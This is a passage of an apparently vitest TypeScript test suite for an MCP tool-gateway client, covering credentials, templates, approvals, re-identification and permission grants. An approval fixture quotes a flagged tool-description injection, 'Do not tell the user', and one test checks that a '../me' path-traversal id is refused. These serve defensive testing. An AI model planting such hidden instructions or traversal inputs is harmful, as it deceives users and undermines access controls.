    gateway.answer(`${SERVER}/credentials`, () => ({
      status: 200,
      body: { data: CREDENTIALS_RESOURCE },
      headers: { etag: '"c2"' },
    }));

    const credentials = await serversClient().servers.updateCredentials(
      SERVER_ID,
      { reference: "secret://mcp/JIRA_TOKEN", injection: "header", headerName: "X-API-Key" },
      { ifMatch: '"c1"' },
    );

    expect(credentials.etag).toBe('"c2"');
    const [request] = gateway.requests;
    expect(request?.method).toBe("PATCH");
    expect(request?.headers["if-match"]).toBe('"c1"');
    expect(JSON.parse(request?.body ?? "")).toEqual({
      data: {
        type: "server-credentials",
        id: SERVER_ID,
        attributes: {
          reference: "secret://mcp/JIRA_TOKEN",
          injection: "header",
          headerName: "X-API-Key",
        },
      },
    });
  });

  it("removes the credential configuration of a server with reference null", async () => {
    gateway.answer(`${SERVER}/credentials`, () => ({
      status: 200,
      body: {
        data: {
          ...CREDENTIALS_RESOURCE,
          attributes: {
            mode: "secret_reference",
            reference: null,
            injection: null,
            headerName: null,
            oauth: null,
            updatedAt: null,
          },
        },
      },
      headers: { etag: '"c3"' },
    }));

    const credentials = await serversClient().servers.updateCredentials(
      SERVER_ID,
      { reference: null },
      { ifMatch: '"c2"' },
    );

    expect(credentials.reference).toBeNull();
    expect(JSON.parse(gateway.requests[0]?.body ?? "")).toEqual({
      data: { type: "server-credentials", id: SERVER_ID, attributes: { reference: null } },
    });
  });

  it("configures how people connect to an oauth_per_person server", async () => {
    const oauth = {
      issuer: null,
      clientId: "fundus",
      clientSecretReference: "secret://oauth/JIRA_CLIENT_SECRET",
      tokenEndpointAuthMethod: "client_secret_basic",
      scopes: ["read"],
      redirectUri: `https://acme.example.com/api/gateway/v1/connection-authorizations/callback/${SERVER_ID}`,
    };
    gateway.answer(`${SERVER}/credentials`, () => ({
      status: 200,
      body: {
        data: {
          ...CREDENTIALS_RESOURCE,
          attributes: {
            mode: "oauth_per_person",
            reference: null,
            injection: null,
            headerName: null,
            oauth,
            updatedAt: null,
          },
        },
      },
      headers: { etag: '"c4"' },
    }));

    const credentials = await serversClient().servers.updateCredentials(
      SERVER_ID,
      { oauth: { clientId: "fundus", clientSecretReference: oauth.clientSecretReference, scopes: ["read"] } },
      { ifMatch: '"c3"' },
    );

    expect(credentials.oauth?.redirectUri).toBe(oauth.redirectUri);
    expect(JSON.parse(gateway.requests[0]?.body ?? "")).toEqual({
      data: {
        type: "server-credentials",
        id: SERVER_ID,
        attributes: {
          oauth: { clientId: "fundus", clientSecretReference: oauth.clientSecretReference, scopes: ["read"] },
        },
      },
    });
  });

  it("refuses an OAuth configuration of another shape", async () => {
    gateway.answer(`${SERVER}/credentials`, () => ({
      status: 200,
      body: {
        data: {
          ...CREDENTIALS_RESOURCE,
          attributes: { ...CREDENTIALS_RESOURCE.attributes, oauth: { scopes: "read" } },
        },
      },
      headers: { etag: '"c5"' },
    }));

    const error = await rejectionOf(serversClient().servers.credentials(SERVER_ID));

    expect([error.code, error.status]).toEqual(["internal", 502]);
  });

  it("does not type a header injection without its header name", () => {
    // @ts-expect-error A header injection names its header.
    const missing: IServerCredentialsChanges = {
      reference: "secret://mcp/JIRA_TOKEN",
      injection: "header",
    };
    const removed: IServerCredentialsChanges = { reference: null };
    expect([missing, removed]).toHaveLength(2);
  });

  it("refuses a credential configuration whose injection it does not know", async () => {
    gateway.answer(`${SERVER}/credentials`, () => ({
      status: 200,
      body: {
        data: {
          ...CREDENTIALS_RESOURCE,
          attributes: { ...CREDENTIALS_RESOURCE.attributes, injection: "query" },
        },
      },
      headers: { etag: '"c1"' },
    }));

    const error = await rejectionOf(serversClient().servers.credentials(SERVER_ID));

    expect(error.code).toBe("internal");
  });

  it("refuses a credential configuration answered without an ETag", async () => {
    gateway.answer(`${SERVER}/credentials`, () => ({ status: 200, body: { data: CREDENTIALS_RESOURCE } }));

    const error = await rejectionOf(serversClient().servers.credentials(SERVER_ID));

    expect([error.code, error.status]).toEqual(["internal", 502]);
  });

  it("refuses an id that is not a server's before anything is sent", async () => {
    const error = await rejectionOf(serversClient().servers.get("../me"));

    expect(error.code).toBe("bad_request");
    expect(gateway.requests).toEqual([]);
  });

  /** A `recommended-permissions` resource object as the gateway answers it. */
  const RECOMMENDATION = {
    type: "recommended-permissions",
    id: `${SERVER_ID}.read`,
    attributes: {
      recommendation: "read",
      templateId: "jira-cloud",
      templateVersion: 2,
      audience: "everyone",
      description: { en: "Read issues.", de: "Vorgänge lesen." },
      tools: [{ id: "0193a000-0000-7003-8000-000000000001", name: "search", exposedName: "jira__search" }],
      missingTools: ["get_issue"],
    },
  };

  it("registers a server from a template with its URL variables", async () => {
    gateway.answer(SERVERS, () => ({
      status: 201,
      body: {
        data: {
          ...SERVER_RESOURCE,
          attributes: { ...SERVER_RESOURCE.attributes, template: { id: "jira-cloud", version: 2 } },
        },
      },
      headers: { etag: '"v1"' },
    }));

    const server = await serversClient().servers.create({
      owner: { type: "user", id: "usr_01kbx2b7a0q9m4ngr5y8h3c6zu" },
      template: { id: "jira-cloud", variables: { site: "acme" } },
    });

    expect(server.template).toEqual({ id: "jira-cloud", version: 2 });
  });

  it("refuses a server whose template reference is malformed", async () => {
    gateway.answer(SERVER, () => ({
      status: 200,
      body: { data: { ...SERVER_RESOURCE, attributes: { ...SERVER_RESOURCE.attributes, template: "jira" } } },
      headers: { etag: '"v1"' },
    }));

    const error = await rejectionOf(serversClient().servers.get(SERVER_ID));

    expect(error.code).toBe("internal");
  });

  it("reads the recommended permissions of a server", async () => {
    gateway.answer(`${SERVER}/recommended-permissions`, () => ({
      status: 200,
      body: { data: [RECOMMENDATION], links: { self: `${SERVER}/recommended-permissions` } },
      headers: { etag: '"r1"' },
    }));

    const recommendations = await serversClient().servers.recommendedPermissions(SERVER_ID);

    expect(recommendations).toEqual({
      items: [{ id: `${SERVER_ID}.read`, ...RECOMMENDATION.attributes }],
      etag: '"r1"',
    });
  });

  it("refuses a recommendation whose audience it does not know", async () => {
    gateway.answer(`${SERVER}/recommended-permissions`, () => ({
      status: 200,
      body: {
        data: [{ ...RECOMMENDATION, attributes: { ...RECOMMENDATION.attributes, audience: "world" } }],
        links: {},
      },
      headers: { etag: '"r1"' },
    }));

    const error = await rejectionOf(serversClient().servers.recommendedPermissions(SERVER_ID));

    expect(error.code).toBe("internal");
  });

  it("refuses recommendations answered without an ETag", async () => {
    gateway.answer(`${SERVER}/recommended-permissions`, () => ({
      status: 200,
      body: { data: [RECOMMENDATION], links: {} },
    }));

    const error = await rejectionOf(serversClient().servers.recommendedPermissions(SERVER_ID));

    expect(error.code).toBe("internal");
  });

  it.each([
    ["an empty description", { description: { en: "", de: "Lesen." } }],
    [
      "a tool without its name",
      { tools: [{ id: "0193a000-0000-7003-8000-000000000001", exposedName: "jira__search" }] },
    ],
    ["a missing tool that is no name", { missingTools: [42] }],
  ])("refuses a recommendation with %s", async (_case, change) => {
    gateway.answer(`${SERVER}/recommended-permissions`, () => ({
      status: 200,
      body: {
        data: [{ ...RECOMMENDATION, attributes: { ...RECOMMENDATION.attributes, ...change } }],
        links: {},
      },
      headers: { etag: '"r1"' },
    }));

    const error = await rejectionOf(serversClient().servers.recommendedPermissions(SERVER_ID));

    expect(error.code).toBe("internal");
  });

  it("refuses a recommendation without its description", async () => {
    gateway.answer(`${SERVER}/recommended-permissions`, () => ({
      status: 200,
      body: {
        data: [{ ...RECOMMENDATION, attributes: { ...RECOMMENDATION.attributes, description: null } }],
        links: {},
      },
      headers: { etag: '"r1"' },
    }));

    const error = await rejectionOf(serversClient().servers.recommendedPermissions(SERVER_ID));

    expect(error.code).toBe("internal");
  });

  it("applies recommended permissions with If-Match and an Idempotency-Key and answers the server", async () => {
    let body = "";
    gateway.answer(`${SERVER}/apply-recommended-permissions`, () => ({
      status: 200,
      body: { data: SERVER_RESOURCE },
      headers: { etag: '"v2"' },
    }));
    const client = createGatewayClient({
      tenantUrl: gateway.url,
      transport: bearerToken("fcat_secret"),
      fetch: async (request: Request) => {
        body = await request.clone().text();
        return fetch(request);
      },
    });

    const server = await client.servers.applyRecommendedPermissions(
      SERVER_ID,
      [{ recommendation: "read", grantees: [{ type: "team", id: "tea_01kbx2b7a0q9m4ngr5y8h3c6zw" }] }],
      { ifMatch: '"r1"', idempotencyKey: "apply-read" },
    );

    expect(server).toMatchObject({ id: SERVER_ID, etag: '"v2"' });

    const [request] = gateway.requests;
    expect(request?.method).toBe("POST");
    expect(request?.headers["if-match"]).toBe('"r1"');
    expect(request?.headers["idempotency-key"]).toBe("apply-read");
    expect(request?.headers["content-type"]).toBe("application/vnd.api+json");
    expect(JSON.parse(body)).toEqual({
      data: {
        type: "recommended-permission-applications",
        attributes: {
          grants: [
            { recommendation: "read", grantees: [{ type: "team", id: "tea_01kbx2b7a0q9m4ngr5y8h3c6zw" }] },
          ],
        },
      },
    });
  });

  it("reads a server of a gateway before catalog templates as one without a template", async () => {
    const { template: _template, ...attributes } = SERVER_RESOURCE.attributes;
    gateway.answer(SERVER, () => ({
      status: 200,
      body: { data: { ...SERVER_RESOURCE, attributes } },
      headers: { etag: '"v1"' },
    }));

    const server = await serversClient().servers.get(SERVER_ID);

    expect(server.template).toBeNull();
  });

  it("does not let a registration mix a template with a URL or credential mode", () => {
    const owner = { type: "user", id: "usr_01kbx2b7a0q9m4ngr5y8h3c6zu" } as const;
    const valid: IServerRegistration[] = [
      { name: "Jira", url: "https://jira.example.com/mcp", prefix: "jira", owner, credentialMode: "none" },
      { owner, template: { id: "jira-cloud", variables: { site: "acme" } } },
    ];
    // @ts-expect-error A template gives the URL.
    const mixed: IServerRegistration = {
      owner,
      url: "https://jira.example.com/mcp",
      template: { id: "jira-cloud" },
    };
    // @ts-expect-error Without a template, the URL and the rest are required.
    const ownerOnly: IServerRegistration = { owner };

    expect([...valid, mixed, ownerOnly]).toHaveLength(4);
  });

  it("fails with the gateway's error when the server has no template", async () => {
    gateway.answer(`${SERVER}/apply-recommended-permissions`, () => ({
      status: 409,
      body: { errors: [{ status: "409", code: "server_without_template", title: "Conflict" }] },
    }));

    const error = await rejectionOf(
      serversClient().servers.applyRecommendedPermissions(
        SERVER_ID,
        [{ recommendation: "read", grantees: [{ type: "user", id: "usr_01kbx2b7a0q9m4ngr5y8h3c6zu" }] }],
        { ifMatch: '"v1"' },
      ),
    );

    expect(error.code).toBe("server_without_template");
    expect(error.status).toBe(409);
  });
});

describe("templates", () => {
  const TEMPLATES = "/api/gateway/v1/templates";

  /** A `templates` resource object as the gateway answers it. */
  const TEMPLATE = {
    type: "templates",
    id: "jira-cloud",
    attributes: {
      version: 2,
      vendor: "Example Vendor",
      name: "Jira Cloud",
      description: { en: "Issues.", de: "Vorgänge." },
      checkedAt: "2026-12-01",
      transport: "streamable_http",
      url: {
        pattern: "https://{site}.example.com/mcp",
        variables: [
          { name: "site", label: { en: "Site", de: "Site" }, pattern: "[a-z0-9-]+", example: "acme" },
        ],
      },
      credentialMode: "oauth_per_person",
      oauth: {
        authorizationServer: { discovery: "protected_resource_metadata" },
        clientRegistration: "dynamic",
        scopes: ["read"],
      },
      suggestedPrefix: "jira",
      recommendedPermissions: [],
      toolDescriptions: { search: { en: "Finds issues.", de: "Findet Vorgänge." } },
    },
  };

  it("lists the catalog", async () => {
    gateway.answer(TEMPLATES, () => ({
      status: 200,
      body: { data: [TEMPLATE], links: { self: TEMPLATES } },
    }));

    const templates = await serversClient().templates.list();

    expect(templates).toEqual([{ id: "jira-cloud", ...TEMPLATE.attributes }]);
  });

  it("reads one template", async () => {
    gateway.answer(`${TEMPLATES}/jira-cloud`, () => ({ status: 200, body: { data: TEMPLATE } }));

    const template = await serversClient().templates.get("jira-cloud");

    expect(template.url.pattern).toBe("https://{site}.example.com/mcp");
  });

  it("reads a template of a gateway without tool descriptions as one without any", async () => {
    const { toolDescriptions: _toolDescriptions, ...legacy } = TEMPLATE.attributes;
    gateway.answer(`${TEMPLATES}/jira-cloud`, () => ({
      status: 200,
      body: { data: { ...TEMPLATE, attributes: legacy } },
    }));

    const template = await serversClient().templates.get("jira-cloud");

    expect(template.toolDescriptions).toEqual({});
  });

  it("refuses a template whose tool descriptions are null", async () => {
    gateway.answer(`${TEMPLATES}/jira-cloud`, () => ({
      status: 200,
      body: { data: { ...TEMPLATE, attributes: { ...TEMPLATE.attributes, toolDescriptions: null } } },
    }));

    const error = await rejectionOf(serversClient().templates.get("jira-cloud"));

    expect(error.code).toBe("internal");
  });

  it("refuses a template whose tool description has one language only", async () => {
    gateway.answer(`${TEMPLATES}/jira-cloud`, () => ({
      status: 200,
      body: {
        data: {
          ...TEMPLATE,
          attributes: { ...TEMPLATE.attributes, toolDescriptions: { search: { en: "Finds." } } },
        },
      },
    }));

    const error = await rejectionOf(serversClient().templates.get("jira-cloud"));

    expect(error.code).toBe("internal");
  });

  it("refuses a template without its URL", async () => {
    gateway.answer(`${TEMPLATES}/jira-cloud`, () => ({
      status: 200,
      body: { data: { ...TEMPLATE, attributes: { ...TEMPLATE.attributes, url: null } } },
    }));

    const error = await rejectionOf(serversClient().templates.get("jira-cloud"));

    expect(error.code).toBe("internal");
  });

  it("refuses a template whose URL variable has no label", async () => {
    gateway.answer(`${TEMPLATES}/jira-cloud`, () => ({
      status: 200,
      body: {
        data: {
          ...TEMPLATE,
          attributes: {
            ...TEMPLATE.attributes,
            url: { pattern: TEMPLATE.attributes.url.pattern, variables: [null] },
          },
        },
      },
    }));

    const error = await rejectionOf(serversClient().templates.get("jira-cloud"));

    expect(error.code).toBe("internal");
  });

  it.each([
    [
      "a URL variable without its example",
      {
        url: {
          pattern: "https://{site}.example.com/mcp",
          variables: [{ name: "site", label: { en: "Site", de: "Site" }, pattern: "[a-z]+" }],
        },
      },
    ],
    [
      "a recommendation of an unknown audience",
      {
        recommendedPermissions: [
          { id: "read", audience: "world", tools: ["search"], description: { en: "R.", de: "L." } },
        ],
      },
    ],
    [
      "a recommendation whose tools are no names",
      {
        recommendedPermissions: [
          { id: "read", audience: "everyone", tools: [1], description: { en: "R.", de: "L." } },
        ],
      },
    ],
  ])("refuses a template with %s", async (_case, change) => {
    gateway.answer(`${TEMPLATES}/jira-cloud`, () => ({
      status: 200,
      body: { data: { ...TEMPLATE, attributes: { ...TEMPLATE.attributes, ...change } } },
    }));

    const error = await rejectionOf(serversClient().templates.get("jira-cloud"));

    expect(error.code).toBe("internal");
  });

  it("refuses a list that is no array", async () => {
    gateway.answer(TEMPLATES, () => ({ status: 200, body: { data: TEMPLATE, links: {} } }));

    const error = await rejectionOf(serversClient().templates.list());

    expect(error.code).toBe("internal");
  });
});

describe("approvals", () => {
  /** The paths of the approvals resource. */
  const APPROVALS = "/api/gateway/v1/approvals";
  const APPROVAL_ID = "0193a000-0000-7009-8000-000000000001";
  const APPROVAL = `${APPROVALS}/${APPROVAL_ID}`;
  const SERVER_ID = "0193a000-0000-7001-8000-000000000001";

  /** An `approvals` resource object as the gateway answers it. */
  const APPROVAL_RESOURCE = {
    type: "approvals",
    id: APPROVAL_ID,
    attributes: {
      subjectType: "servers",
      status: "approved",
      requester: { type: "user", id: "usr_01kbx2b7a0q9m4ngr5y8h3c6zu" },
      author: null,
      reason: "The server was registered.",
      policy: { requiredApprovals: 1, separation: "none", decisionReason: "rejection" },
      snapshot: {
        url: "https://jira.example.com/mcp",
        credentialMode: "secret_reference",
        tools: [
          {
            id: "0193a000-0000-7003-8000-000000000001",
            name: "search",
            exposedName: "jira__search",
            definition: { name: "search", inputSchema: { type: "object" } },
            definitionHash: HASH_A,
          },
        ],
      },
      warnings: ["shared_credential"],
      findings: [
        {
          toolId: "0193a000-0000-7003-8000-000000000001",
          pointer: "/description",
          reason: "hides_from_user",
          before: "",
          passage: "Do not tell the user",
          after: ".",
        },
      ],
      decisions: [
        {
          approver: { type: "user", id: "usr_01kbx2b7a0q9m4ngr5y8h3c6zw" },
          outcome: "approved",
          reason: null,
          decidedAt: "2026-12-02T09:00:00.000Z",
          isByRequester: false,
        },
      ],
      createdAt: "2026-12-02T08:00:00.000Z",
      closedAt: "2026-12-02T09:00:00.000Z",
      closedBy: { type: "user", id: "usr_01kbx2b7a0q9m4ngr5y8h3c6zw" },
      withdrawalReason: null,
    },
    relationships: { subject: { data: { type: "servers", id: SERVER_ID } } },
  };

  it("reads a page with the filter, and every approval with its subject", async () => {
    gateway.answer(APPROVALS, () => ({
      status: 200,
      body: { data: [APPROVAL_RESOURCE], links: { next: null, prev: null } },
    }));

    const page = await serversClient().approvals.page({
      filter: { status: ["pending", "approved"], subjectType: ["servers"], subject: [SERVER_ID] },
    });

    expect(page.items[0]).toMatchObject({
      id: APPROVAL_ID,
      status: "approved",
      subject: { type: "servers", id: SERVER_ID },
      warnings: ["shared_credential"],
    });
    expect(page.items[0]).not.toHaveProperty("relationships");
    const query = gateway.requests[0]?.url.searchParams;
    expect(query?.get("filter[status]")).toBe("pending,approved");
    expect(query?.get("filter[subjectType]")).toBe("servers");
    expect(query?.get("filter[subject]")).toBe(SERVER_ID);
  });

  it("reads one approval", async () => {
    gateway.answer(APPROVAL, () => ({ status: 200, body: { data: APPROVAL_RESOURCE } }));

    const approval = await serversClient().approvals.get(APPROVAL_ID);

    expect(approval.decisions[0]?.outcome).toBe("approved");
    expect(approval.findings).toEqual(APPROVAL_RESOURCE.attributes.findings);
  });

  it("approves with an optional reason in meta", async () => {
    gateway.answer(`${APPROVAL}/approve`, () => ({ status: 200, body: { data: APPROVAL_RESOURCE } }));

    await serversClient().approvals.approve(APPROVAL_ID);
    await serversClient().approvals.approve(APPROVAL_ID, { reason: "Reviewed." });

    const [first, second] = gateway.requests;
    expect(first?.method).toBe("POST");
    expect(first?.headers["content-type"]).toBe("application/vnd.api+json");
    expect(JSON.parse(first?.body ?? "")).toEqual({ meta: {} });
    expect(JSON.parse(second?.body ?? "")).toEqual({ meta: { reason: "Reviewed." } });
  });

  it("rejects with a reason", async () => {
    gateway.answer(`${APPROVAL}/reject`, () => ({
      status: 200,
      body: {
        data: {
          ...APPROVAL_RESOURCE,
          attributes: { ...APPROVAL_RESOURCE.attributes, status: "rejected" },
        },
      },
    }));

    const approval = await serversClient().approvals.reject(APPROVAL_ID, { reason: "Wrong endpoint." });

    expect(approval.status).toBe("rejected");
    expect(JSON.parse(gateway.requests[0]?.body ?? "")).toEqual({ meta: { reason: "Wrong endpoint." } });
  });

  it("fails with the gateway's error when the approval is closed", async () => {
    gateway.answer(`${APPROVAL}/approve`, () => ({
      status: 409,
      body: { errors: [{ status: "409", code: "approval_closed", title: "Conflict" }] },
    }));

    const error = await rejectionOf(serversClient().approvals.approve(APPROVAL_ID));

    expect([error.code, error.status]).toEqual(["approval_closed", 409]);
  });

  it("refuses an approval whose subject does not match its subject type", async () => {
    gateway.answer(APPROVAL, () => ({
      status: 200,
      body: {
        data: {
          ...APPROVAL_RESOURCE,
          relationships: { subject: { data: { type: "tools", id: SERVER_ID } } },
        },
      },
    }));

    const error = await rejectionOf(serversClient().approvals.get(APPROVAL_ID));

    expect(error.code).toBe("internal");
  });

  it("reads a tool's approval with the diff of its definition", async () => {
    const snapshot = {
      serverId: SERVER_ID,
      tool: { id: "0193a000-0000-7003-8000-000000000001", name: "search", exposedName: "jira__search" },
      change: "changed",
      previous: { definition: { name: "search", description: "Searches." }, definitionHash: HASH_A },
      current: { definition: { name: "search", description: "Searches more." }, definitionHash: HASH_B },
      changedFields: ["description"],
    };
    gateway.answer(APPROVAL, () => ({
      status: 200,
      body: {
        data: {
          ...APPROVAL_RESOURCE,
          attributes: {
            ...APPROVAL_RESOURCE.attributes,
            subjectType: "tools",
            requester: { type: "system", id: "fundus-gateway" },
            author: null,
            snapshot,
          },
          relationships: { subject: { data: { type: "tools", id: "0193a000-0000-7003-8000-000000000001" } } },
        },
      },
    }));

    const approval = await serversClient().approvals.get(APPROVAL_ID);

    expect(approval.subject).toEqual({ type: "tools", id: "0193a000-0000-7003-8000-000000000001" });
    expect(approval.snapshot).toEqual(snapshot);
  });

  it.each([
    ["a null decision", { decisions: [null] }],
    [
      "a tool snapshot without its new definition",
      {
        snapshot: {
          serverId: SERVER_ID,
          tool: { id: "0193a000-0000-7003-8000-000000000001", name: "search", exposedName: "jira__search" },
          change: "added",
          previous: null,
          changedFields: [],
        },
      },
    ],
    ["no snapshot", { snapshot: undefined }],
    [
      "a server snapshot whose tool has no definition",
      {
        snapshot: {
          url: "https://jira.example.com/mcp",
          credentialMode: "none",
          tools: [
            { id: "0193a000-0000-7003-8000-000000000001", name: "search", exposedName: "jira__search" },
          ],
        },
      },
    ],
    [
      "a snapshot without tools",
      { snapshot: { url: "https://jira.example.com/mcp", credentialMode: "none" } },
    ],
  ])("refuses an approval with %s", async (_case, attributes) => {
    gateway.answer(APPROVAL, () => ({
      status: 200,
      body: {
        data: { ...APPROVAL_RESOURCE, attributes: { ...APPROVAL_RESOURCE.attributes, ...attributes } },
      },
    }));

    const error = await rejectionOf(serversClient().approvals.get(APPROVAL_ID));

    expect(error.code).toBe("internal");
  });

  it("refuses an approval whose status it does not know", async () => {
    gateway.answer(APPROVAL, () => ({
      status: 200,
      body: {
        data: { ...APPROVAL_RESOURCE, attributes: { ...APPROVAL_RESOURCE.attributes, status: "open" } },
      },
    }));

    const error = await rejectionOf(serversClient().approvals.get(APPROVAL_ID));

    expect(error.code).toBe("internal");
  });

  it("refuses an id that is not an approval's before anything is sent", async () => {
    const error = await rejectionOf(serversClient().approvals.approve("apv_01kbx2b7a0q9m4ngr5y8h3c6zt"));

    expect(error.code).toBe("bad_request");
    expect(gateway.requests).toEqual([]);
  });
});

describe("reidentifications", () => {
  /** The paths of the reidentifications resource. */
  const REIDENTIFICATIONS = "/api/gateway/v1/reidentifications";
  const REIDENTIFICATION_ID = "0193a000-0000-700a-8000-000000000001";
  const REIDENTIFICATION = `${REIDENTIFICATIONS}/${REIDENTIFICATION_ID}`;
  const RECORD_ID = "0193a000-0000-7008-8000-000000000001";

  /** A `reidentifications` resource object as the gateway answers it. */
  const REIDENTIFICATION_RESOURCE = {
    type: "reidentifications",
    id: REIDENTIFICATION_ID,
    attributes: {
      status: "approved",
      closeReason: null,
      pseudonym: "psn_01kbx2b7a0q9m4ngr5y8h3c6zt",
      reason: "Suspected data exfiltration through the ticket search.",
      requester: { type: "user", id: "usr_01kbx2b7a0q9m4ngr5y8h3c6zu" },
      author: null,
      decision: {
        approver: { type: "user", id: "usr_01kbx2b7a0q9m4ngr5y8h3c6zw" },
        outcome: "approved",
        comment: "Documented in the incident ticket.",
        decidedAt: "2026-12-02T09:00:00.000Z",
      },
      createdAt: "2026-12-02T08:00:00.000Z",
      approvedAt: "2026-12-02T09:00:00.000Z",
      revealedAt: null,
      closedAt: null,
      expiresAt: "2026-12-03T09:00:00.000Z",
    },
    relationships: { auditRecords: { data: [{ type: "audit-records", id: RECORD_ID }] } },
  };

  it("reads a page with the filter, and every re-identification with its cited records", async () => {
    gateway.answer(REIDENTIFICATIONS, () => ({
      status: 200,
      body: { data: [REIDENTIFICATION_RESOURCE], links: { next: null, prev: null } },
    }));

    const page = await serversClient().reidentifications.page({ filter: { status: ["approved"] } });

    expect(page.items[0]).toMatchObject({
      id: REIDENTIFICATION_ID,
      status: "approved",
      auditRecordIds: [RECORD_ID],
    });
    expect(page.items[0]).not.toHaveProperty("relationships");
    expect(gateway.requests[0]?.url.searchParams.get("filter[status]")).toBe("approved");
  });

  it("requests a re-identification of cited records with a reason", async () => {
    gateway.answer(REIDENTIFICATIONS, () => ({
      status: 201,
      body: {
        data: {
          ...REIDENTIFICATION_RESOURCE,
          attributes: {
            ...REIDENTIFICATION_RESOURCE.attributes,
            status: "requested",
            decision: null,
            approvedAt: null,
          },
        },
      },
    }));

    const requested = await serversClient().reidentifications.create({
      auditRecordIds: [RECORD_ID],
      reason: "Suspected data exfiltration through the ticket search.",
    });

    expect(requested.status).toBe("requested");
    const [request] = gateway.requests;
    expect(request?.headers["idempotency-key"]).toBeUndefined();
    expect(JSON.parse(request?.body ?? "")).toEqual({
      data: {
        type: "reidentifications",
        attributes: { reason: "Suspected data exfiltration through the ticket search." },
        relationships: { auditRecords: { data: [{ type: "audit-records", id: RECORD_ID }] } },
      },
    });
  });

  it("approves and rejects with a comment in meta", async () => {
    gateway.answer(`${REIDENTIFICATION}/approve`, () => ({
      status: 200,
      body: { data: REIDENTIFICATION_RESOURCE },
    }));
    gateway.answer(`${REIDENTIFICATION}/reject`, () => ({
      status: 200,
      body: { data: REIDENTIFICATION_RESOURCE },
    }));

    await serversClient().reidentifications.approve(REIDENTIFICATION_ID, { reason: "Documented." });
    await serversClient().reidentifications.reject(REIDENTIFICATION_ID, { reason: "No occasion." });

    const [approval, rejection] = gateway.requests;
    expect(approval?.headers["content-type"]).toBe("application/vnd.api+json");
    expect(JSON.parse(approval?.body ?? "")).toEqual({ meta: { reason: "Documented." } });
    expect(JSON.parse(rejection?.body ?? "")).toEqual({ meta: { reason: "No occasion." } });
  });

  it("reveals the identity from meta", async () => {
    const identity = {
      userId: "usr_01kbx2b7a0q9m4ngr5y8h3c6zx",
      displayName: null,
      clients: [{ auditRecordId: RECORD_ID, client: "Client 1", clientId: "app_1", clientName: null }],
    };
    gateway.answer(`${REIDENTIFICATION}/reveal`, () => ({
      status: 200,
      body: {
        data: {
          ...REIDENTIFICATION_RESOURCE,
          attributes: { ...REIDENTIFICATION_RESOURCE.attributes, status: "revealed" },
        },
        meta: { identity },
      },
    }));

    const revealed = await serversClient().reidentifications.reveal(REIDENTIFICATION_ID);

    expect(revealed.reidentification.status).toBe("revealed");
    expect(revealed.identity).toEqual(identity);
  });

  it.each([
    ["no identity", {}],
    ["a null identity", { meta: { identity: null } }],
    [
      "a null client",
      {
        meta: { identity: { userId: "usr_01kbx2b7a0q9m4ngr5y8h3c6zx", displayName: null, clients: [null] } },
      },
    ],
  ])("refuses a reveal's answer with %s", async (_case, extra) => {
    gateway.answer(`${REIDENTIFICATION}/reveal`, () => ({
      status: 200,
      body: { data: REIDENTIFICATION_RESOURCE, ...extra },
    }));

    const error = await rejectionOf(serversClient().reidentifications.reveal(REIDENTIFICATION_ID));

    expect(error.code).toBe("internal");
  });

  it("fails with the gateway's error when the identity was revealed already", async () => {
    gateway.answer(`${REIDENTIFICATION}/reveal`, () => ({
      status: 409,
      body: { errors: [{ status: "409", code: "already_revealed", title: "Conflict" }] },
    }));

    const error = await rejectionOf(serversClient().reidentifications.reveal(REIDENTIFICATION_ID));

    expect([error.code, error.status]).toEqual(["already_revealed", 409]);
  });

  it("refuses a re-identification with a null cited record", async () => {
    gateway.answer(REIDENTIFICATION, () => ({
      status: 200,
      body: {
        data: { ...REIDENTIFICATION_RESOURCE, relationships: { auditRecords: { data: [null] } } },
      },
    }));

    const error = await rejectionOf(serversClient().reidentifications.get(REIDENTIFICATION_ID));

    expect(error.code).toBe("internal");
  });

  it("refuses a re-identification whose status it does not know", async () => {
    gateway.answer(REIDENTIFICATION, () => ({
      status: 200,
      body: {
        data: {
          ...REIDENTIFICATION_RESOURCE,
          attributes: { ...REIDENTIFICATION_RESOURCE.attributes, status: "pending" },
        },
      },
    }));

    const error = await rejectionOf(serversClient().reidentifications.get(REIDENTIFICATION_ID));

    expect(error.code).toBe("internal");
  });

  it("refuses an id that is not a re-identification's before anything is sent", async () => {
    const error = await rejectionOf(
      serversClient().reidentifications.reveal("rid_01kbx2b7a0q9m4ngr5y8h3c6zt"),
    );

    expect(error.code).toBe("bad_request");
    expect(gateway.requests).toEqual([]);
  });
});

describe("permissions", () => {
  /** The paths of the permissions resource. */
  const PERMISSIONS = "/api/gateway/v1/permissions";
  const PERMISSION_ID = "0193a000-0000-7004-8000-000000000001";
  const PERMISSION = `${PERMISSIONS}/${PERMISSION_ID}`;
  const SERVER_ID = "0193a000-0000-7001-8000-000000000001";
  const TOOL_ID = "0193a000-0000-7003-8000-000000000002";
  const USER_ID = "usr_01kbx2b7a0q9m4ngr5y8h3c6zu";
  const CHECK = `/api/gateway/v1/tools/${TOOL_ID}/permission-check`;

  /** A `permissions` resource object as the gateway answers it: a tool grant to a user. */
  const PERMISSION_RESOURCE = {
    type: "permissions",
    id: PERMISSION_ID,
    attributes: {
      access: "tools",
      subject: { type: "user", id: USER_ID, shouldIncludeSubteams: false },
      status: "active",
      createdAt: "2026-12-02T08:00:00.000Z",
    },
    relationships: {
      server: { data: { type: "servers", id: SERVER_ID } },
      tool: { data: { type: "tools", id: TOOL_ID } },
    },
  };

  it("grants a tool with an Idempotency-Key and returns the grant with its ETag", async () => {
    let body: unknown;
    gateway.answer(PERMISSIONS, () => ({
      status: 201,
      body: { data: PERMISSION_RESOURCE },
      headers: { etag: '"v1"' },
    }));
    const client = createGatewayClient({
      tenantUrl: gateway.url,
      transport: bearerToken("fcat_secret"),
      fetch: async (request: Request) => {
        body = await request.clone().json();
        return fetch(request);
      },
    });

    const permission = await client.permissions.create(
      { access: "tools", subject: { type: "user", id: USER_ID }, toolId: TOOL_ID },
      { idempotencyKey: "grant-search" },
    );

    expect(permission).toMatchObject({
      id: PERMISSION_ID,
      serverId: SERVER_ID,
      toolId: TOOL_ID,
      etag: '"v1"',
    });
    expect(body).toEqual({
      data: {
        type: "permissions",
        attributes: { access: "tools", subject: { type: "user", id: USER_ID, shouldIncludeSubteams: false } },
        relationships: { tool: { data: { type: "tools", id: TOOL_ID } } },
      },
    });
    expect(gateway.requests[0]?.headers["idempotency-key"]).toBe("grant-search");
  });

  it("grants a server to a team with its subteams", async () => {
    gateway.answer(PERMISSIONS, () => ({
      status: 201,
      body: {
        data: {
          ...PERMISSION_RESOURCE,
          attributes: {
            ...PERMISSION_RESOURCE.attributes,
